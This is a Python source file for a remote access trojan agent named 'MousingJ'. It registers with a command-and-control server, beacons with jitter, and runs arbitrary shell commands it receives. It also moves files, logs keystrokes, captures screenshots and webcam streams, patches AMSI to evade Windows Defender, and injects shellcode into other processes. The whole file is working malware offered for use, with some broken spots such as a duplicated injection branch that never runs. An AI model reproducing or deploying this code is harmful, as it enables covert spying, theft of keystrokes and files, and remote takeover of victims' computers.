import getpass , requests , base64 ,uuid , platform
import os , subprocess ,  time , json , threading , random
import encrypt , io , urllib3 , ctypes , cv2 , atexit

from cryptography.fernet import Fernet
from PIL import ImageGrab
from pynput import keyboard

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    with open("AGENT_PUBLIC_KEY.txt", "rb") as key_file:
        SERVER_PUBLIC_KEY = key_file.read()
except FileNotFoundError:
    print("[!] ERROR: Cannot find the Public Key file!")
    exit()


class Agent:

 def __init__(self , c2_url='PUT YOUR C2 URL HERE'):
   
   self.c2_url = c2_url
   self.agent_id = str(uuid.uuid4())[:8].upper() 
        
   self.session_aes_key = Fernet.generate_key()
   self.crypto = encrypt.CryptoManager(self.session_aes_key)
        
   locked_key = encrypt.encrypt_aes_with_rsa(SERVER_PUBLIC_KEY, self.session_aes_key)
   self.safe_locked_key = base64.b64encode(locked_key).decode('utf-8')

   self.is_streaming = False
   self.stream_cap = None

   self.log_data = ""

 def sleep_with_jitter(self, base_delay, jitter_percent):
    variation = base_delay * jitter_percent
    actual_sleep = base_delay + random.uniform(-variation, variation)
    time.sleep(actual_sleep)

 def patch_amsi(self):
    try:
        lib = ctypes.windll.LoadLibrary("amsi.dll")

        ctypes.windll.kernel32.GetProcAddress.argtypes = [ctypes.c_void_p, ctypes.c_char_p]
        ctypes.windll.kernel32.GetProcAddress.restype = ctypes.c_void_p
        ctypes.windll.kernel32.VirtualProtect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.POINTER(ctypes.c_ulong)]
        ctypes.windll.kernel32.RtlMoveMemory.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t]

        addr = ctypes.windll.kernel32.GetProcAddress(lib._handle, b"AmsiScanBuffer")
        
        if not addr:
            return "[!] AMSI patch failed: Could not find AmsiScanBuffer address."

        patch = bytearray([0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3])
        
        old_protect = ctypes.c_ulong()
        ctypes.windll.kernel32.VirtualProtect(addr, len(patch), 0x40, ctypes.byref(old_protect))
        
        patch_arr = (ctypes.c_char * len(patch)).from_buffer(patch)
        ctypes.windll.kernel32.RtlMoveMemory(addr, patch_arr, len(patch))
        
        ctypes.windll.kernel32.VirtualProtect(addr, len(patch), old_protect, ctypes.byref(old_protect))
        
        return "[+] AMSI successfully patched. Windows Defender is now blind to script execution."
    except Exception as e:
        return f"[!] AMSI patch failed: {str(e)}"

 def capture_webcam(self):
    if self.is_streaming:
        return "[!] Error: Stream is active. Stop the loop before taking a single shot."
        
    try:
        cap = cv2.VideoCapture(0, cv2.CAP_DSHOW) 

        if not cap.isOpened():
            return "[!] Could not open webcam."
        
        cap.set(cv2.CAP_PROP_BUFFERSIZE , 1)
        
        for _ in range(10):
            ret, frame = cap.read()
            
        if ret:
            _, buffer = cv2.imencode('.jpg', frame)
            jpg_as_text = base64.b64encode(buffer).decode('utf-8')
            return f"DATA:IMAGE:{jpg_as_text}"
        else:
            return "[!] Failed to grab frame."
            
    except Exception as e:
        return f"[!] Webcam error: {str(e)}"
        
    finally:
        if 'cap' in locals():
            cap.release()
    
 def _snapshot_worker(self, interval=1): 
        try:
            self.stream_cap = cv2.VideoCapture(0, cv2.CAP_DSHOW) 
            while self.is_streaming:
                ret , frame = self.stream_cap.read()
                if ret:
                    small_frame = cv2.resize(frame, (640, 480))
                    
                    _, buffer = cv2.imencode('.jpg', small_frame, [cv2.IMWRITE_JPEG_QUALITY, 30])
                    jpg_as_text = base64.b64encode(buffer).decode('utf-8')
                    
                    json_string = json.dumps({"task_id": "STREAM", "output": f"DATA:IMAGE:{jpg_as_text}"})
                    encrypted_bytes = self.crypto.encrypt(json_string)
                    requests.post(f"{self.c2_url}/api/agent/{self.agent_id}/result", data=encrypted_bytes, verify=False)
                    
                time.sleep(interval)
        except Exception as e:
            print(f"[!] Camera Stream Crashed: {str(e)}")
        finally:
            if self.stream_cap is not None:
                self.stream_cap.release()
                self.stream_cap = None

 def cleanup_hardware(self):
     self.is_streaming = False
     if self.stream_cap is not None:
         self.stream_cap.release()
        

 def on_press(self, key):
    global log_data
    try:
        self.log_data += key.char
    except AttributeError:
        self.log_data += f" [{key}] "

    

 def process_injection(target_pid, shellcode_hex):
    try:
        shellcode = bytes.fromhex(shellcode_hex)
        
        PROCESS_ALL_ACCESS = (0x000F0000 | 0x00100000 | 0xFFFF)
        MEM_COMMIT = 0x1000
        PAGE_READWRITE = 0x04
        PAGE_EXECUTE_READ = 0x20

        handle = ctypes.windll.kernel32.OpenProcess(PROCESS_ALL_ACCESS, False, int(target_pid))
        
        remote_mem = ctypes.windll.kernel32.VirtualAllocEx(handle, 0, len(shellcode), MEM_COMMIT, PAGE_READWRITE)
        
        ctypes.windll.kernel32.WriteProcessMemory(handle, remote_mem, shellcode, len(shellcode), None)
        
        old_protect = ctypes.c_ulong()
        ctypes.windll.kernel32.VirtualProtectEx(handle, remote_mem, len(shellcode), PAGE_EXECUTE_READ, ctypes.byref(old_protect))
        
        ctypes.windll.kernel32.CreateRemoteThread(handle, None, 0, remote_mem, 0, 0, None)
        
        return f"[+] Successfully injected into PID {target_pid}"
    except Exception as e:
        return f"[!] Injection failed: {str(e)}"

 def register(self):
        payload = {
            "agent_id": self.agent_id,
            "aes_key": self.safe_locked_key
        }
        try:
            print(f"[*] Attempting to reach: {self.c2_url}/api/register")
            res = requests.post(f"{self.c2_url}/api/register", json=payload, verify=False, timeout=5)
            
            print(f"[*] Connected! Server returned HTTP {res.status_code}")
            if res.status_code == 200:
                print("[+] Handshake successful! C2 has our AES key.")
                return True
            else:
                print(f"[-] Server rejected registration. Reason: {res.text}")
                
        except Exception as e:
            print(f"[-] Network Error: {e}")
            
        return False

 def beacon(self):
        print(f"[+] Agent {self.agent_id} starting beaconing...")
        
        self.base_delay = 5
        self.jitter_percent = 0.1
        
        while True:
            try:
                stats = {
                    "id": self.agent_id,
                    "hostname": platform.node(),
                    "os": platform.system(),
                    "arch": platform.machine(),
                    "pid": os.getpid(),
                    "cwd": os.getcwd(),
                    "username": getpass.getuser()
                }
                res = requests.post(f"{self.c2_url}/api/checkin", json=stats ,verify=False)
                
                if res.status_code == 200:
                    data = res.json()
                    
                    self.base_delay = int(data.get("global_sleep", 5))
                    self.jitter_percent = int(data.get("global_jitter", 10)) / 100
                    
                    tasks = data.get("tasks", [])
                    for task in tasks:
                        self.execute_task(task)
                        
            except Exception:
                pass 
            
            self.sleep_with_jitter(self.base_delay, self.jitter_percent)

 def execute_task(self, task):
        task_id = task['id']
        command = task['command'].strip()


        if command == "__kill__":
            print("[!] Received kill signal. Shutting down...")
            self.cleanup_hardware()
            print("Agent terminated.")
            os._exit(0)
        
        elif command.lower().startswith('cd '):
            target_dir = command[3:].strip()
            try:
                os.chdir(target_dir)
                output_text = f"[+] Changed directory to {os.getcwd()}"
            except Exception:
                output_text = f"[-] Directory not found: {target_dir}"

        elif command.lower().startswith("__download__"):
            target_file = command[13:].strip()
            try:
                with open(target_file , "rb") as orb:
                    file_data = base64.b64encode(orb.read()).decode('utf-8')

                    filename = os.path.basename(target_file)
                    output_text = f"BASE64_DL:{filename}|{file_data}"

            except Exception as e:
                output_text = f"[!] Download failed: {str(e)}"

        elif command.lower().startswith("__upload__"):
            parts = command[11:].split('::')
            filename = parts[0].strip()
            
            dest_path = parts[1].strip() if len(parts) > 1 else filename
            
            try:
                file_url = f"{self.c2_url}/api/agent/{self.agent_id}/download/{filename}"
                r = requests.get(file_url , verify=False)
                
                if r.status_code == 200:
                    target_dir = os.path.dirname(dest_path)
                    if target_dir:
                        os.makedirs(target_dir, exist_ok=True)
                        
                    with open(dest_path, "wb") as f:
                        f.write(r.content)
                    output_text = f"[+] Uploaded successfully to {os.path.abspath(dest_path)}"
                else:
                    output_text = f"[-] Server returned {r.status_code} during upload."
            except Exception as e:
                output_text = f"[!] Upload failed: {str(e)}"

        elif command.lower() == "__stream_start__":
            if not self.is_streaming:
                self.is_streaming = True
                threading.Thread(target=self._snapshot_worker, args=(2,), daemon=True).start()
                output_text = "[+] Snapshot stream started."
            else:
                output_text = "[-] Stream is already running."

        elif command == '__stream_stop__':
            self.is_streaming = False
            output_text = "[+] Stopping snapshot stream..."


        elif command.lower().startswith('start '):
            target_program = command[6:].strip()
            try:
                subprocess.Popen(target_program , shell=True)
                output_text = f"[+] Successfully launched: {command}"
            except Exception as e:
                output_text = f"[!] Failed to launch process: {str(e)}"
        
        elif command == '__keylog_start__':
            threading.Thread(target=keyboard.Listener(on_press=self.on_press).start, daemon=True).start()
            output_text = "[+] Keylogger started in background."

        elif command == '__keylog_dump__':
            output_text = f"--- KEYLOG DUMP ---\n{self.log_data}"
            self.log_data = "" 

        elif command.lower() == "__screenshot__":
            try:
                screenshot = ImageGrab.grab()

                buffer = io.BytesIO()
                screenshot.save(buffer , format='PNG')

                img_str = base64.b64encode(buffer.getvalue()).decode('utf-8')

                output_text = f"BASE64_IMG:{img_str}"
            
            except Exception as e:
                output_text = f"[!] Screenshot failed: {str(e)}"

        elif command == '__webcam__':
            output_text = self.capture_webcam()
            
        elif command == '__amsi_patch__':
            output_text = self.patch_amsi()

        elif command == "__get_processes__":
            try:
                raw_output = subprocess.check_output("tasklist /FO CSV /NH", shell=True).decode('utf-8', errors='ignore')
                
                proc_list = []
                for line in raw_output.strip().split('\n'):
                    parts = line.split('","')
                    if len(parts) >= 2:
                        p_name = parts[0].replace('"', '')
                        p_id = parts[1].replace('"', '')
                        proc_list.append(f"{p_name} (PID: {p_id})")
                
                joined_list = "|".join(proc_list)
                output_text = f"PROCESS_LIST:{joined_list}"
                
            except Exception as e:
                output_text = f"[!] Failed to get processes: {str(e)}"
            
        elif command.startswith('__set_sleep '):
            new_delay = int(command.split(' ')[1])
            self.base_delay = new_delay
            output_text = f"[+] Beacon interval set to {new_delay}s"

        elif command.lower().startswith('__inject__'):
            parts = command.split(' ')
            if len(parts) < 3:
                output_text = "[-] Usage: __migrate__ <PID> <HEX_SHELLCODE>"
            else:
                target_pid = parts[1]
                shellcode_hex = parts[2]
                output_text = self.process_injection(target_pid, shellcode_hex)

        elif command.lower().startswith('__inject__'):
            target_app = command[11:].strip()

            try:
                CREATE_NO_WINDOW = 0x08000000
                subprocess.Popen(target_app, creationflags=CREATE_NO_WINDOW)
                output_text = f"[+] Successfully spawned {target_app} as a hidden process."
            except Exception as e:
                output_text = f"[!] Injection/Spawn failed: {str(e)}"


        else:
            try:
                result = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT, timeout=13)
                output_text = result.decode('utf-8', errors='ignore')
                
            except subprocess.TimeoutExpired:
                output_text = "[!] Command timed out. (Defender likely suspended or blocked the child process!)"
                
            except subprocess.CalledProcessError as e:
                output_text = f"[!] Command failed:\n{e.output.decode('utf-8', errors='ignore')}"
                
            except Exception as e:
                output_text = f"[!] Error executing command: {str(e)}"
        
        response_dict = {
            "task_id": task_id,
            "output": output_text
        }

        json_string = json.dumps(response_dict)
        encrypted_bytes = self.crypto.encrypt(json_string)
        
        requests.post(
            f"{self.c2_url}/api/agent/{self.agent_id}/result", 
            data = encrypted_bytes,
            verify=False
        )

       

if __name__ == "__main__":
    print("[*] Starting MousingJ Agent...")
    agent = Agent()
    atexit.register(agent.cleanup_hardware)

    while not agent.register():
        print("[-] Sleeping for 5 seconds before retrying...\n")
        time.sleep(5)
    agent.beacon()